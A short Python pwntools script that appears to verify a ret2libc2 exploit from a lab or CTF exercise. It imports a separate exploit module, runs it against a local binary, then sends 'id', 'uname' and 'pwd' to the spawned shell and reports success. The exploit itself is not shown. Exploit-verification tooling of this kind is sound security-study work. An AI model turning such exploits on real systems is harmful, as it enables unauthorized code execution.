#!/usr/bin/env python3
"""非交互式验证 ret2libc2 利用, 输出可直接作为证据保存。

用法: 在本目录执行 python3 verify.py
依赖: exp5.py
"""

import sys
import time

from pwn import *

import exp5


def main():
    p = process(exp5.BINARY)
    exp5.exploit(p)
    # 稍等 system 启动子 shell, 避免命令与 payload 挤进同一次 stdio 读缓冲。
    time.sleep(0.3)
    p.sendline(b'echo PWNED; id; uname -m; pwd; exit')
    out = p.recvrepeat(2)
    sys.stdout.write(out.decode('utf-8', 'replace'))
    ok = b'PWNED' in out and b'uid=' in out
    print(f'\n[verify] result = {"OK" if ok else "FAILED"}')
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
